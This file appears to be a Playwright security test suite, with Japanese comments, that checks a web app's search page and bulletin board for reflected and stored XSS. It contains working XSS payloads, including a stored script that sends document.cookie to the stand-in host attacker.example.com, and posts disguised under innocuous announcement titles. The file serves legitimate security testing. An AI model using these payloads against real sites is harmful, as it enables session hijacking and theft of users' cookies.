/**
 * XSS（反射型・格納型）
 * ブラウザで実際にスクリプトが実行されるか確認する。
 * curlでは確認できないブラウザレンダリング後の挙動を検証。
 */
import { test, expect } from '@playwright/test';
import { login } from './helpers';

test.describe('XSS攻撃', () => {

  test('反射型XSS: 検索キーワードがHTMLに出力される', async ({ page }) => {
    await login(page);

    // alert() が発火するか dialog イベントで検知
    let alertFired = false;
    page.on('dialog', async dialog => {
      alertFired = true;
      console.log(`[!!!] alert() 発火: "${dialog.message()}"`);
      await dialog.dismiss();
    });

    await page.goto('/search/results?q=<script>alert(1)</script>');
    await page.waitForTimeout(1000);

    if (alertFired) {
      console.log('[!!!] 反射型XSS 実行確認');
    } else {
      // ペイロードがHTMLに含まれているか確認
      const html = await page.content();
      if (html.includes('<script>alert(1)</script>')) {
        console.log('[!] 反射型XSS: ペイロードがエスケープなしでHTML出力されている');
      }
    }
  });

  test('反射型XSS: img onerror ペイロード', async ({ page }) => {
    await login(page);

    let xssFired = false;
    page.on('dialog', async dialog => {
      xssFired = true;
      await dialog.dismiss();
    });

    const payload = encodeURIComponent('<img src=x onerror=alert(document.cookie)>');
    await page.goto(`/search/results?q=${payload}`);
    await page.waitForTimeout(1500);

    if (xssFired) {
      console.log('[!!!] img onerror XSS 実行確認（Cookie窃取可能）');
    }
  });

  test('格納型XSS: 掲示板に投稿してブラウザで閲覧', async ({ page }) => {
    await login(page);

    // カテゴリIDを取得
    await page.goto('/bulletin');
    const catLink = page.locator('a[href*="/bulletin/categories/"]').first();
    const catHref = await catLink.getAttribute('href') ?? '/bulletin/categories/1';
    const catId = catHref.split('/').pop() ?? '1';

    // XSSペイロードを投稿
    await page.goto('/bulletin/posts/create');
    await page.selectOption('select[name="category_id"]', catId);
    await page.fill('input[name="title"]', '重要なお知らせ（システムメンテナンス）');
    await page.fill('textarea[name="body"]',
      '<script>document.write("<img src=//attacker.example.com/c?"+document.cookie+">")</script>'
    );
    // ページには投稿フォーム以外にナビのログアウトフォームにも
    // button[type="submit"] があり、曖昧なセレクタだとそちらを
    // クリックしてしまう（ログアウトして/に飛ぶ）ため、フォームを限定する。
    await page.click('form[action*="/bulletin/posts"] button[type="submit"]');
    await page.waitForURL('**/bulletin/posts/**');

    // 投稿ページを別コンテキスト（被害者）として閲覧
    const postUrl = page.url();
    console.log(`[+] XSSペイロード投稿: ${postUrl}`);

    const victimContext = await page.context().browser()!.newContext();
    const victimPage = await victimContext.newPage();

    let scriptExecuted = false;
    victimPage.on('dialog', async dialog => {
      scriptExecuted = true;
      console.log(`[!!!] 格納型XSS: 被害者ブラウザでスクリプト実行 "${dialog.message()}"`);
      await dialog.dismiss();
    });

    // 被害者として投稿ページを閲覧（別セッション）
    await victimPage.goto(postUrl);
    await victimPage.waitForTimeout(2000);

    const html = await victimPage.content();
    if (html.includes('<script>') || html.includes('onerror=')) {
      console.log('[!] 格納型XSS: ペイロードがエスケープなしで出力されている');
    }
    if (scriptExecuted) {
      console.log('[!!!] 格納型XSS: スクリプト実行確認');
    }

    await victimContext.close();
  });

  test('格納型XSS: img onerror でCookie窃取', async ({ page }) => {
    await login(page);

    await page.goto('/bulletin');
    const catLink = page.locator('a[href*="/bulletin/categories/"]').first();
    const catHref = await catLink.getAttribute('href') ?? '/bulletin/categories/1';
    const catId = catHref.split('/').pop() ?? '1';

    // より検知されにくいペイロード
    await page.goto('/bulletin/posts/create');
    await page.selectOption('select[name="category_id"]', catId);
    await page.fill('input[name="title"]', '社内アンケートのご案内');
    await page.fill('textarea[name="body"]',
      '<img src=x onerror="alert(\'XSS:\'+(document.cookie||\'no-cookie\'))">'
    );
    await page.click('form[action*="/bulletin/posts"] button[type="submit"]');
    await page.waitForURL('**/bulletin/posts/**');
    const postUrl = page.url();

    // 被害者として閲覧
    const victimCtx = await page.context().browser()!.newContext();
    const victimPage = await victimCtx.newPage();
    let cookieStolen = '';
    victimPage.on('dialog', async dialog => {
      cookieStolen = dialog.message();
      console.log(`[!!!] Cookie窃取: "${cookieStolen}"`);
      await dialog.dismiss();
    });
    await victimPage.goto(postUrl);
    await victimPage.waitForTimeout(2000);

    if (cookieStolen) {
      console.log('[!!!] 格納型XSS + Cookie窃取 成功');
    }
    await victimCtx.close();
  });
});
